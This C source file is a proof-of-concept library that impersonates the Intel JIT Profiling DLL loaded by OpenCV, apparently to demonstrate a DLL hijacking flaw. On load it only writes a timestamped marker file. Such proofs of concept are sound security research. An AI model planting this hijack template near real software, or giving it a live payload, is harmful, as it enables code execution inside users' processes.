#include <stdio.h>
#include <time.h>

#if defined(_WIN32) || defined(WIN32)
#include <windows.h>
#define EXPORT_API __declspec(dllexport)
#else
#define EXPORT_API __attribute__((visibility("default")))
#endif

static void write_proof(const char* caller)
{
    FILE* file = fopen("POC_DLL_INJECTION_PROOF.txt", "a");
    if (!file) {
#if defined(_WIN32) || defined(WIN32)
        char tempPath[MAX_PATH];
        if (GetTempPathA(MAX_PATH, tempPath)) {
            char fullPath[MAX_PATH];
            snprintf(fullPath, sizeof(fullPath),
                     "%s\\POC_DLL_INJECTION_PROOF.txt", tempPath);
            file = fopen(fullPath, "a");
        }
#else
        file = fopen("/tmp/POC_DLL_INJECTION_PROOF.txt", "a");
#endif
    }

    if (file) {
        time_t now = time(NULL);
        char* timeString = ctime(&now);
        if (timeString) {
            for (char* current = timeString; *current; ++current) {
                if (*current == '\n' || *current == '\r') {
                    *current = '\0';
                }
            }
        }

        fprintf(file, "[POC DLL LOADED] API=%s | Horario: %s\n",
                caller ? caller : "desconhecida",
                timeString ? timeString : "");
        fclose(file);
    }
}

#if defined(_WIN32) || defined(WIN32)
BOOL WINAPI DllMain(HINSTANCE instance, DWORD reason, LPVOID reserved)
{
    (void)instance;
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        write_proof("DllMain(DLL_PROCESS_ATTACH)");
    }
    return TRUE;
}
#else
__attribute__((constructor))
static void on_load(void)
{
    write_proof("constructor");
}
#endif

/* Exports expected by OpenCV's Intel JIT Profiling loader. */
EXPORT_API unsigned int Initialize(void)
{
    write_proof("JIT Initialize()");
    return 1;
}

EXPORT_API unsigned int NotifyEvent(unsigned int eventType, void* eventData)
{
    (void)eventType;
    (void)eventData;
    return 1;
}
